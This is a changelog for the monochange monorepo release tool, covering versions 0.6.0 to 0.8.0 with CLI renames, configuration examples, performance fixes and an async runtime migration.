Workspace-level `versioned_files` defaults now apply to manually configured and auto-discovered packages. Release preparation now ignores missing formatted fields by default, and `missing_field_behavior = "add"` can be used for shared version files that should create missing package entries.

For example, this shared `versions.json` file now creates missing package keys during release preparation:

```toml
[defaults]
package_type = "npm"
versioned_files = [
	{ path = "versions.json", format = "json", fields = ["packages.{{ name }}"], missing_field_behavior = "add" },
]

[package.app]
path = "packages/app"
```

When `versions.json` starts as:

```json
{
	"packages": {}
}
```

Releasing `app` to `1.2.3` updates it to:

```json
{
	"packages": {
		"app": "1.2.3"
	}
}
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #609](https://github.com/monochange/monochange/pull/609)

## [0.8.0](https://github.com/monochange/monochange/releases/tag/v0.8.0) (2026-06-04)

### 💥 Breaking Change

#### Remove the `mc` binary alias

The release now ships and documents only the `monochange` executable. The packaged `mc` binary alias has been removed.

Before:

```sh
mc check
mc versions --format json
mc step:validate
mc release --dry-run
```

After:

```sh
monochange check
monochange versions --format json
monochange step validate
monochange release --dry-run
```

##### Rationale

The CLI should have a single canonical executable name. Keeping a bundled alias made installation archives larger, complicated release archive expectations, and caused documentation and automation to drift between `mc` and `monochange`. Users who prefer a short command can still define their own shell alias or wrapper locally, but monochange no longer installs or maintains that alias as part of the public API.

##### Migration guidance

Replace calls to `mc` with `monochange` in CI workflows, local scripts, package manager hooks, agent instructions, and documentation.

If a repository wants to keep a local shorthand, define it outside monochange. For example:

```nu
alias mc = monochange
```

Do not rely on package archives, `cargo binstall`, npm packages, or release downloads containing an `mc` executable. Automation should invoke `monochange` directly so it works consistently across all installation methods.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #597](https://github.com/monochange/monochange/pull/597) · _Related issues:_ [#35](https://github.com/monochange/monochange/issues/35)

#### Move user-defined CLI commands under `monochange run`

Repository-defined commands from `[cli.<name>]` tables in `monochange.toml` now execute through the `monochange run <name>` namespace instead of occupying top-level CLI command names.

Before:

```toml
[cli.release]
description = "Prepare a release"
steps = [
	{ type = "PrepareRelease", dry_run = true },
]
```

```sh
monochange release --dry-run
monochange publish --registry npm
monochange validate-workspace
```

After:

```toml
[cli.release]
description = "Prepare a release"
steps = [
	{ type = "PrepareRelease", dry_run = true },
]
```

```sh
monochange run release --dry-run
monochange run publish --registry npm
monochange run validate-workspace
```

The `monochange.toml` command definitions do not need to move or change shape. The invocation path is the breaking change.

##### Rationale

Top-level CLI names are now reserved for built-in monochange commands such as `check`, `change`, `release`, `versions`, `step`, and `run`. Moving repository-defined commands under `run` prevents a project-local command from shadowing a built-in command added in a future release, and it makes automation easier to read: `monochange run <name>` always means “execute a command from this repository's config.”

##### Migration guidance

Update every script, CI workflow, release workflow, agent skill, and README command that invokes a `[cli.<name>]` command directly:

- `monochange release-pr` becomes `monochange run release-pr` when `release-pr` is defined in `monochange.toml`.
- `monochange publish --dry-run` becomes `monochange run publish --dry-run` when `publish` is defined in `monochange.toml`.
- `monochange validate-workspace` becomes `monochange run validate-workspace` when `validate-workspace` is defined in `monochange.toml`.

Do not add `run` for built-in commands. For example, keep `monochange check`, `monochange versions --format json`, and `monochange step validate` as built-in command invocations.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #597](https://github.com/monochange/monochange/pull/597) · _Related issues:_ [#35](https://github.com/monochange/monochange/issues/35)

#### Move built-in step commands from `step:*` names to `step *` subcommands

Built-in step commands now live under the `monochange step` command namespace instead of using colon-delimited top-level command names. This makes the CLI hierarchy explicit and leaves top-level command names available for stable product commands.

Before:

```sh
monochange step:validate
monochange step:discover --format json
monochange step:prepare-release --dry-run --format json
monochange step:publish-packages --dry-run
```

After:

```sh
monochange step validate
monochange step discover --format json
monochange step prepare-release --dry-run --format json
monochange step publish-packages --dry-run
```

The command behavior, flags, and output formats are otherwise intended to stay the same. Only the command path changes.

##### Migration guidance

Update automation, documentation, scripts, and agent instructions by replacing the `step:` prefix with the nested `step` subcommand. For example:

- `monochange step:validate` becomes `monochange step validate`.
- `monochange step:affected-packages --format json --verify` becomes `monochange step affected-packages --format json --verify`.
- `cargo run -p monochange --bin monochange -- step:config --format json` becomes `cargo run -p monochange --bin monochange -- step config --format json`.

This is a breaking CLI change because old `step:*` command names are no longer the canonical command API.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #597](https://github.com/monochange/monochange/pull/597) · _Related issues:_ [#35](https://github.com/monochange/monochange/issues/35)

### 🚀 Feature

#### Add group package max bump controls

Allow version group package entries to use table syntax with `max_bump` so a member can cap how much its own changes raise the group version. String package entries keep the existing behavior and table entries default to `max_bump = "major"`; `max_bump = "none"` keeps the package aligned with the group without allowing that package's own changes to raise the group bump.

Rename CLI snapshot bump-cap fields from `max_semver_bump` to `max_bump`.

```json
{
	"commands": [
		{
			"path": ["experimental"],
			"max_bump": "minor"
		}
	]
}
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #602](https://github.com/monochange/monochange/pull/602)

#### Add normalized CLI snapshots

Add a `monochange_snapshot` crate for normalized command-surface snapshots and expose `mc snapshot` plus the global `--snapshot` flag. The snapshot output gives agents and CI a structured view of supported commands, options, arguments, standard entrypoints, and extractor provenance.

For example, a CLI can produce a normalized snapshot with a stable schema version and extractor provenance:

```json
{
	"schema_version": "0.1",
	"kind": "cli-surface",
	"tool": {
		"name": "mc",
		"version": "0.7.0"
	},
	"provenance": {
		"extractor": "clap",
		"confidence": "high"
	},
	"commands": [
		{
			"path": ["snapshot"],
			"max_bump": "major",
			"hidden": false
		}
	]
}
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #593](https://github.com/monochange/monochange/pull/593)

#### Add explicit versions list and sync commands

Added `monochange versions list` for flat package/group version inventory and `monochange versions sync` for the existing dependency synchronization behavior. The legacy bare `monochange versions` form still works but now warns that it is deprecated.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #603](https://github.com/monochange/monochange/pull/603)

### 🐛 Fixed

#### Refresh documentation command examples

Update documentation, package readmes, and generated skill command inventory so examples use the current CLI shape: `monochange versions` for dependency synchronization, `monochange step <name>` for built-in steps, and `monochange run <name>` for configured workflows.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #600](https://github.com/monochange/monochange/pull/600)

#### Fix release output format rendering

Prevent skipped workflow step inputs from forcing `mc release` JSON output and keep release summaries aligned with the command-level output format.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #595](https://github.com/monochange/monochange/pull/595)

#### Skip empty release records by default

Avoid writing release record artifacts for empty release plans unless `write_empty_release_record` is enabled.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #594](https://github.com/monochange/monochange/pull/594)

## [0.7.0](https://github.com/monochange/monochange/releases/tag/v0.7.0) (2026-06-03)

### 🚀 Feature

#### Improve API classification followups

Add advisory validation guidance, public dependency propagation, precise ECMAScript function signatures, and Dart API snapshot support.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #586](https://github.com/monochange/monochange/pull/586)

#### Add API change classification

Add `mc change classify` to classify API-impacting semantic changes and recommend package bumps in markdown or JSON output.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #584](https://github.com/monochange/monochange/pull/584)

#### Add `auto_discover` to ecosystem configuration

Each `[ecosystems.*]` section now supports an `auto_discover` table that tells monochange to walk the workspace for packages matching `include` glob patterns. Discovered packages inherit defaults from the ecosystem and workspace, with explicit `[package.*]` entries taking priority.

```toml
[ecosystems.cargo]
enabled = true
versioned_files = ["Cargo.toml"]
auto_discover = { include = ["crates/*"] }

# Only packages that deviate from defaults need explicit entries:
[package.monochange_schema]
path = "crates/monochange_schema"
release = true
tag = true
```

The `auto_discover` table supports:

- `include` (required): glob patterns for directories to scan
- `exclude`: glob patterns to skip within included paths
- `id`: optional template for generated package IDs; defaults to `{{ name }}` and supports `name`, `path`, `sanitized_path`, `manifest`, and `ecosystem` variables
- `defaults`: package-level defaults for all auto-discovered packages (`tag`, `release`, `version_format`)

Precedence: `[package.*]` explicit > `[ecosystems.*].auto_discover.defaults` > `[defaults]`

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #579](https://github.com/monochange/monochange/pull/579)

#### Use snake_case for durable JSON schemas

Normalize durable monochange JSON schemas, release records, and CLI/report outputs to snake_case while preserving migration support for legacy camelCase release records.

```json
{
	"schema_version": "0.4",
	"kind": "monochange.release_record"
}
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #589](https://github.com/monochange/monochange/pull/589)

### 🐛 Fixed

#### Validate API-aligned changeset bumps

Affected changeset checks now compare requested release bumps with API classification output. Understated changesets fail so CI can catch risky releases, while overstated changesets report warnings for maintainers to inspect.

```json
{
	"requested": "patch",
	"recommended": "major",
	"status": "failed"
}
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #592](https://github.com/monochange/monochange/pull/592)

#### Improve `mc check` lint diagnostics

Show lint rule IDs first in check output, add `--verbose` details, derive line and column locations from lint spans, avoid running regular package lint rules against unmanaged packages, and keep npm workspace-protocol checks opt-in by default.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #587](https://github.com/monochange/monochange/pull/587)

#### Improve `mc check` onboarding defaults

Add per-ecosystem `baseline` lint presets and make generated `monochange.toml` files start with those softer presets. Baseline presets keep onboarding diagnostics as warnings or opt out of formatting-style checks so existing repositories can adopt `mc check` before escalating to `recommended` or `strict`.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #591](https://github.com/monochange/monochange/pull/591) · _Closed issues:_ [#588](https://github.com/monochange/monochange/issues/588)

#### Add npm placeholder publish OTP support

Allow npm placeholder publishing to receive a one-time password for accounts that require 2FA during publish operations.

Before, `mc placeholder-publish` and `mc step:placeholder-publish` could only invoke `npm publish` without an OTP, causing npm `EOTP` failures for publish-time 2FA accounts.

After, pass a fresh code with `--otp`:

```sh
mc placeholder-publish --otp 123456
mc step:placeholder-publish --from HEAD --otp 123456
```

The generated npm process receives the code through `NPM_CONFIG_OTP`, keeping it out of command arguments, reports, and failure messages.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #590](https://github.com/monochange/monochange/pull/590)

#### Harden dark-area performance feedback

Provider API clients now set explicit connection and request timeouts so release and pull-request operations against GitLab, Gitea, Forgejo, and GitHub fail with context instead of appearing to hang indefinitely.

External command steps now emit heartbeat progress while a child process is still running but not producing stdout or stderr, giving users and agents feedback during slow lockfile, registry, and publish commands.

CLI progress now emits machine-readable phase status events for discovery, release preparation, provider API, registry readiness, rate-limit planning, placeholder publish, and package publish steps.

Discovery benchmarks now cover generated npm, Deno, Python, Go, and mixed-ecosystem repositories at 50, 100, and 500 packages.

Python discovery now skips `.egg-info` directories by suffix instead of treating `*.egg-info` as a literal directory name, avoiding unnecessary scans of package metadata in large Python repositories.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #581](https://github.com/monochange/monochange/pull/581)

## [0.6.8](https://github.com/monochange/monochange/releases/tag/v0.6.8) (2026-05-31)

### 🚀 Feature

#### Add `step:validate` to `mc check` by default

`mc check` now includes Cargo version-group validation that was previously only run by `mc step:validate`. This means `mc check` catches inconsistent workspace version groups in Cargo manifests that the lint step alone would miss.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #574](https://github.com/monochange/monochange/pull/574)

### 🐛 Fixed

#### Document lint rule catalog

Expand the linting reference with the available presets, every built-in lint rule, and the `changesets/summary.require_description` option.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #570](https://github.com/monochange/monochange/pull/570)

#### Add criterion benchmarks for check/validation pipeline

Adds `check_validation` benchmarks to measure:

- `validate_versioned_files_content_with_config` with increasing package counts (10, 50, 100) to verify glob deduplication stays O(N)
- `validate_workspace_with_config` with pre-loaded config vs reloading
- Config load vs validate comparison to quantify the `_with_config` optimization benefit (60µs vs 5.7ms — 95% reduction)

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #578](https://github.com/monochange/monochange/pull/578) · _Related issues:_ [#576](https://github.com/monochange/monochange/issues/576)

#### Eliminate redundant config loads and deduplicate glob validation in `mc check`

The `mc check` command was loading workspace configuration three times: once in `run_check_command`, once in `validate_workspace`, and once in `validate_versioned_files_content`. Each load discovers and parses all manifest files, so the triple-load was wasteful.

This change adds `validate_workspace_with_config` and `validate_versioned_files_content_with_config` variants that accept a pre-loaded `&WorkspaceConfiguration`, avoiding redundant I/O.

Additionally, versioned file glob patterns (e.g. `**/*.pubspec.yaml`) are now deduplicated across all packages. In repos with 50+ packages, each inheriting the same ecosystem-level glob pattern, the glob was expanded separately for every package — walking the entire repo directory tree each time. Deduplicating to validate each unique glob once eliminates this O(P×G) blowup, reducing `mc check` time from ~28s to ~3s on large monorepos (a ~90% improvement).

Also adds a progress message ("Validating workspace…") during the validation phase of `mc check`.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #576](https://github.com/monochange/monochange/pull/576)

#### Cover group regex versioned files

Add integration coverage for group-level regex `versioned_files` updates alongside Dart manifest versioned files.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #572](https://github.com/monochange/monochange/pull/572) · _Related issues:_ [#559](https://github.com/monochange/monochange/issues/559)

## [0.6.7](https://github.com/monochange/monochange/releases/tag/v0.6.7) (2026-05-30)

### 🚀 Feature

#### Add generic format versioned files

Add `versioned_files` format mode for explicit version updates in JSON, TOML, YAML/YML, and env files without ecosystem-specific dependency handling.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #569](https://github.com/monochange/monochange/pull/569)

### 🐛 Fixed

#### Include mc in release archives for cargo-binstall

Ship both `monochange` and `mc` binaries in GitHub release archives so `cargo binstall monochange` can install the non-optional `mc` binary.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #566](https://github.com/monochange/monochange/pull/566)

#### Speed up CLI startup

Version and help paths now avoid full workspace validation. Full config loading now deduplicates inherited versioned-file glob validation and resolves glob checks against one ignored-file-aware workspace walk instead of repeatedly scanning the filesystem.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #568](https://github.com/monochange/monochange/pull/568)

#### Speed up release command step evaluation

Avoid building full template contexts for simple release command steps, literal commands, and direct input forwarding. This makes dry-run releases in large workspaces surface progress immediately and evaluate skipped command steps much faster.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #565](https://github.com/monochange/monochange/pull/565)

<details>
<summary><strong>Documentation</strong></summary>

#### Document lint rule catalog

Expand the linting reference with the available presets, every built-in lint rule, and the `changesets/summary.require_description` option.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #570](https://github.com/monochange/monochange/pull/570)

</details>

## [0.6.6](https://github.com/monochange/monochange/releases/tag/v0.6.6) (2026-05-29)

### 🐛 Fixed

#### Preserve native manifest updates before versioned_files

Apply `versioned_files` changes on top of native manifest updates so dependency constraints can be rewritten without clobbering package version fields.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #562](https://github.com/monochange/monochange/pull/562)

#### Fix versioned_files clobbering version field

Prevent `versioned_files` from updating the `version` field in native manifests unless explicitly specified in the `fields` configuration. This applies to all ecosystems: Cargo, Dart, Deno, npm, Python, and Go.

Previously, the version field would be overwritten whenever a group had `versioned_files` listed, even without `version` in the `fields` array.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #560](https://github.com/monochange/monochange/pull/560)

#### Skip config loading for --version and --help flags

Previously, every CLI invocation loaded workspace configuration from disk before parsing arguments. This meant `mc --version` and `mc --help` paid the cost of reading and parsing monochange.toml even though they don't need configuration.

The fix adds a fast path that parses arguments with the base command (no config-loaded subcommands) first. If the result is --version or root-level --help, it returns immediately without touching disk.

Benchmark results (release build, 50 runs each):

- --version: 8ms (was already fast in release, but avoids config I/O)
- --help: 8ms
- init --help: 9ms
- check --help: 9ms
- step:validate --help: 9ms

Also exports build_command_for_root for production use and adds scripts/benchmark-commands.sh for PR regression detection.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #561](https://github.com/monochange/monochange/pull/561)

#### Skip async initialization for --version flag

Previously, `mc --version` initialized the full Tokio runtime, rustls crypto provider, and tracing subscriber before printing the version. Now a synchronous fast path checks for --version/-V before any async initialization, reducing latency from ~7ms to ~4ms.

Also removed the redundant rustls crypto provider installation from run_cli_binary_from_env — it's already lazily installed by build_http_client in monochange_hosting when an HTTP request is made.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #563](https://github.com/monochange/monochange/pull/563)

## [0.6.5](https://github.com/monochange/monochange/releases/tag/v0.6.5) (2026-05-29)

### 🐛 Fixed

#### Add JSON schema annotation to init template

The generated `monochange.toml` now includes a `#:schema` directive at the top, enabling automatic validation in editors that support JSON Schema annotations (e.g., VS Code with Even Better TOML).

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #556](https://github.com/monochange/monochange/pull/556)

#### Fix versioned_files clobbering version field

Prevent `versioned_files` from updating the `version` field in native manifests unless explicitly specified in the `fields` configuration. This applies to all ecosystems: Cargo, Dart, Deno, npm, Python, and Go.

Previously, the version field would be overwritten whenever a group had `versioned_files` listed, even without `version` in the `fields` array.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #560](https://github.com/monochange/monochange/pull/560)

#### Eliminate redundant directory traversals in ecosystem discovery

Each ecosystem adapter (Dart, Cargo, Deno, npm) previously called `find_all_manifests` twice during package discovery — once to find workspace manifests and again to find all manifests for standalone packages. This doubled the wall-clock time for large monorepos.

The fix refactors each adapter to call `find_all_manifests` once and reuse the results for both workspace and standalone discovery, and removes the now-unused `find_workspace_manifests` helper functions.

Benchmark results (51-package Dart monorepo):

- Before: ~40ms
- After: ~14ms (65% improvement)

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #558](https://github.com/monochange/monochange/pull/558)

## [0.6.4](https://github.com/monochange/monochange/releases/tag/v0.6.4) (2026-05-28)

### 🐛 Fixed

#### Fix ANSI color bleeding between CLI step outputs

When subprocess output (e.g. from cargo, git) contained ANSI color codes without trailing reset sequences, the color state would leak into subsequent step output, spinner rendering, and progress lines. This caused brownish/yellowish color bleeding visible when Prepare Release ran before other steps.

Added `\x1b[0m` (ANSI reset) to all output paths:

- Raw subprocess log lines in `log_command_output`
- Line-clear sequences in `print_line` and `stop_spinner`
- Spinner rendering in the animation thread
- Phase timing detail lines

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #553](https://github.com/monochange/monochange/pull/553)

## [0.6.3](https://github.com/monochange/monochange/releases/tag/v0.6.3) (2026-05-28)

### 🚀 Feature

#### Polish `mc versions` command

Rename `mc sync versions` to top-level `mc versions` with plan/apply abstraction, `--format text|json` output, unsupported ecosystem reporting, and snapshot-tested CLI output. Add Criterion benchmark coverage and documentation.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #540](https://github.com/monochange/monochange/pull/540) · _Related issues:_ [#539](https://github.com/monochange/monochange/issues/539)

### 🐛 Fixed

#### Document `mc versions` command with full ecosystem coverage

Update documentation and skill to accurately describe the `mc versions` command:

- **All ecosystems supported**: Cargo, Dart, Deno, Go, npm, and Python
- **Usage examples**: `--dry-run`, `--format json`, `--strategy exact/caret/compatible`
- **Ecosystem details**: Each adapter's manifest scanning behavior documented

Fix incorrect reference in start-here guide that described `mc versions` as read-only (it actually writes to manifests).

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #552](https://github.com/monochange/monochange/pull/552)

#### Support `--version` flag on mc CLI

The root clap command was missing `.version()`, causing `mc --version` to be rejected as an unexpected argument. Added `CARGO_PKG_VERSION` registration so the flag now works correctly.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #551](https://github.com/monochange/monochange/pull/551)

## [0.6.2](https://github.com/monochange/monochange/releases/tag/v0.6.2) (2026-05-27)

### 🚀 Feature

#### Add `mc sync versions` command for internal dependency synchronization

Add a new CLI subcommand `mc sync versions` that synchronizes internal dependency version references across workspace packages to match each package's canonical version.

- **`VersionStrategy` enum** in `monochange_core` controls constraint format: `Default`, `Exact`, `Caret`, `Compatible`.
- **`DependencySyncChange` struct** in `monochange_core` reports what changed (dependency name, section, old value, new value).
- **`sync_internal_dependency_versions()`** in `monochange_dart` scans pubspec.yaml `dependencies`, `dev_dependencies`, and `dependency_overrides` for internal workspace references and computes the target version constraint. Under `resolution: workspace`, `path:` references are converted to versioned constraints.
- **`sync_internal_dependency_versions()`** in `monochange_npm` scans package.json for internal workspace dependencies, skipping `workspace:*` protocol references.
- **CLI subcommand** `mc sync versions [--dry-run] [--strategy <default|exact|caret|compatible>]` orchestrates discovery, version map building, and per-ecosystem sync.
- **`--dry-run`** flag shows what would change without writing files.

Currently supports **Dart** and **npm** ecosystems. Other ecosystems will be added in follow-up changes.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #538](https://github.com/monochange/monochange/pull/538) · _Related issues:_ [#536](https://github.com/monochange/monochange/issues/536), [#537](https://github.com/monochange/monochange/issues/537)

### 🐛 Fixed

#### Refresh documentation audit coverage

Updates documentation, CLI help text, package README content, and packaged skill guidance so the documented command surface matches the current monochange CLI and release workflow behavior.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #546](https://github.com/monochange/monochange/pull/546)

#### Add `Inline` metadata style and make it the default

Context blocks in changelog entries now render as a single inline paragraph joined with `·` instead of separate lines.

When a review request (PR/MR) link is available, commit links are omitted since the PR already identifies the change. When no review request link exists, commit links are included as before.

The existing `Plain` and `Blockquote` styles continue to render commit links unconditionally. The `Omit` style hides all metadata as before.

**Before (default: `plain`):**

```markdown
# Add release summary panel

_Owner:_ @user _Review:_ [PR #123](https://...) _Introduced in:_ [`abc1234`](https://...) _Related issues: #456
```

**After (default: `inline`):**

```markdown
# Add release summary panel

_Owner:_ @user · _Review:_ [PR #123](https://...) · _Related issues: #456
```

Set `metadata_style = "inline"` (now the default), `"plain"`, `"blockquote"`, or `"omit"` under `[changelog.style]` in `monochange.toml`.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #532](https://github.com/monochange/monochange/pull/532) · _Related issues:_ [#123](https://github.com/monochange/monochange/issues/123), [#456](https://github.com/monochange/monochange/issues/456)

#### Enforce version constraints for Dart workspace resolution internal deps

The `dart/internal-path-dependency-policy` lint rule now enforces version constraints (not `path:` references) when a pubspec declares `resolution:
workspace`. Dart workspace resolution resolves versioned internal dependencies to local workspace packages automatically, so `path:` references are redundant and can cause publishing issues.

**Before:** With `resolution: workspace`, internal deps using either `path:` or version constraints would pass the lint.

**After:** With `resolution: workspace`, internal deps must use version constraints — `path:` references now produce a lint failure with the message "use version constraints (not `path:`) when resolution is workspace".

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #536](https://github.com/monochange/monochange/pull/536)

#### Allow Dart workspace resolution for internal dependencies

Dart linting now treats `resolution: workspace` as a valid internal package resolution mode, so versioned internal dependencies in `pubspec.yaml` files no longer fail the internal path dependency policy when Dart will resolve them from the workspace.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #534](https://github.com/monochange/monochange/pull/534)

#### Skip gitignored release staging paths

Release staging now skips gitignored paths before git inspection, avoiding failures on ignored symlink descendants such as FVM Flutter SDK files.

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #545](https://github.com/monochange/monochange/pull/545) · _Closed issues:_ [#541](https://github.com/monochange/monochange/issues/541)

#### Fix placeholder publish skipping external-mode packages

Previously, `mc step:placeholder-publish` skipped packages configured with `publish.mode = "external"`, showing messages like "package opted out of built-in publishing". This was incorrect because placeholder publishing is a bootstrap utility separate from normal release publishing.

Now placeholder publishing proceeds for all publishable packages regardless of `publish.mode`. The following safeguards remain in effect:

- `publish.enabled = false` still opts out completely
- Private/unpublishable package metadata is still respected
- Registry support limitations are still enforced

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) · _Review:_ [PR #543](https://github.com/monochange/monochange/pull/543) · _Closed issues:_ [#542](https://github.com/monochange/monochange/issues/542)

## [0.6.1](https://github.com/monochange/monochange/releases/tag/v0.6.1) (2026-05-24)

### 🚀 Feature

#### Resilient discovery and Dart/Flutter ecosystem unification

###### Discovery no longer crashes on unfamiliar ecosystems

`mc init` and `discover_all` now gracefully handle errors from individual ecosystem adapters. When an adapter (e.g. npm) fails in a monorepo that doesn't use that ecosystem (e.g. a Dart monorepo), the error is logged as a warning and discovery continues with remaining adapters instead of aborting. The npm adapter's `expand_member_patterns` also guards against workspace glob patterns that resolve to directories without a `package.json`.

###### Flutter merged into the Dart ecosystem

`Ecosystem::Flutter` and `PackageType::Flutter` have been removed. Flutter packages use `Ecosystem::Dart` with an `is_flutter` metadata flag on the package record, since Flutter and Dart share `pubspec.yaml`, `pub.dev`, and the same tooling. The publish and lockfile commands now check this metadata to choose `flutter pub get`/`flutter pub publish` vs `dart pub get`/`dart pub publish`. Config files that use the string `"flutter"` are deserialized to `Ecosystem::Dart` or `PackageType::Dart` for backward compatibility.

```toml
# Before (still works, maps to dart ecosystem):
[[packages]]
type = "flutter"

# After (preferred):
[[packages]]
type = "dart"
```

_Owner:_ [@ifiokjr](https://github.com/ifiokjr) _Review:_ [PR #530](https://github.com/monochange/monochange/pull/530) _Introduced in:_ [`7a1ef20`](https://github.com/monochange/monochange/commit/7a1ef2061ac22a0bb9918b113009d468aa471083)

## [0.6.0](https://github.com/monochange/monochange/releases/tag/v0.6.0) (2026-05-23)

### 💥 Breaking Change

#### Async migration: Tokio async runtime end-to-end

This is a **breaking change** that migrates the entire CLI and workspace from synchronous I/O to Tokio async. All public APIs that previously returned `Result<T, E>` directly now return `impl Future<Output = Result<T, E>>` and must be `.await`ed.

The migration was made to reduce release-planning latency by overlapping external work, adding cancellation and timeout boundaries around hosted-source requests, and removing repeated manifest discovery from common policy paths. On a 200-package / 500-changeset / 500-commit fixture, the direct step-command benchmark matrix improved across every measured command with `0` regressions. Across the eight-command matrix, wall-clock time dropped by about **45% on average** (geometric mean about **3.0× faster**, arithmetic mean about **8.3× faster** because the fastest policy paths improved dramatically).

Notable wins:

- `mc step:affected-packages --dry-run --format json` improved from `1442.3 ms` to `35.8 ms` — about **40.3× faster** — by using configuration-only package/group indexes for changeset-policy checks instead of paying full manifest discovery cost.
- The explicit no-changeset affected-package path now completes in about `7.7 ms`, roughly **159× faster** than the pre-optimization async implementation.
- `mc step:diagnose-changesets --dry-run --format json` improved from `3072.2 ms` to `184.9 ms` — about **16.6× faster** — by using the same fast config-id path before falling back to discovery.
- `mc step:prepare-release --dry-run --format json` improved from `2374.8 ms` to `858.5 ms` — about **2.8× faster** — while retaining deterministic release output.
- Short command startup stayed fast by using a current-thread Tokio runtime for `mc`, `monochange`, and `xtask`; previously noisy commands such as `step:config` and `step:display-versions` now benchmark faster than `main`.

##### Breaking changes — Public API signatures

###### `monochange_core`

- **`git_command`** now returns `std::process::Command` (unchanged for inspection compatibility), but all execution functions (`git_checkout`, `git_clone`, `git_commit`, `git_push`, `git_fetch`, `git_merge`, `git_default_branch_name`, `git_rebase`, `git_create_branch`, `git_delete_branch`, `git_tag_create`, `git_read_tree`, `git_status`, etc.) are now `async fn` returning `impl Future`. Callers must `.await` these.
- **`DiscoverOptions`**, **`discover_workspace`**, and all git helper functions are now async.

###### `monochange_hosting`

- **All provider trait methods** (`verify_release_branch`, `publish_release`, `retarget_release_tags`, `create_release_pull_request`, `update_release_pull_request`, `find_existing_pull_request`, `find_existing_merge_request`, `find_existing_release`, `enrich_changeset_context`, `default_branch_name`, `no_identity`) are now `async fn`. Implementors must update their trait implementations.
- Provider lookup functions (`get_hosting_provider`, `get_provider`) remain sync.

###### `monochange_github`, `monochange_gitea`, `monochange_gitlab`, `monochange_forgejo`

- **All public sync entry points** that previously used `Runtime::new().block_on()` internally are now `async fn`; the sync bridge helper is kept only for tests. Public `async fn` signatures include:
  - `publish_release`, `find_existing_pull_request`, `find_existing_release`, `default_branch_name`, `create_change_request`, `verify_release_branch`, `retarget_release_tags`, `enrich_changeset_context`, `no_identity`
- **`reqwest::blocking::Client`** replaced with async `reqwest::Client` throughout.
- **`github_runtime()` / `gitea_runtime()` / etc.** removed from public API (only available as `#[cfg(test)]` helpers).

###### `monochange_publish`

- **`filter_pending_publish_requests`**, **`filter_pending_publish_requests_with_transport`**, **`registry_version_exists`**, **`crates_io_version_exists`**, **`crates_io_index_version_exists`** are now `async fn`. Callers must `.await`.
- **`execute_publish_requests`**, **`execute_publish_requests_with_progress`**, **`execute_publish_requests_with_process`**, **`execute_publish_requests_with_process_and_progress`**, and **`run_placeholder_publish`** are now async.
- **`reqwest::blocking::Client`** replaced with async `reqwest::Client` throughout.
- **`registry_client()`** is now a sync function returning `MonochangeResult<Client>` (no longer async).

###### `monochange`

- **`cli_runtime::block_on_in_context`** is now a `#[cfg(test)]` `pub(crate)` helper for compatibility tests; production code awaits async APIs directly.
- **`publish_source_change_request`**, **`publish_readiness::publish_plan_package_filter_from_readiness_artifact`**, **`plan_publish_rate_limits`**, and all async CLI step handlers are now `async fn`.
- **`run_publish_packages`**, **`run_publish_packages_with_resume`** remain async.
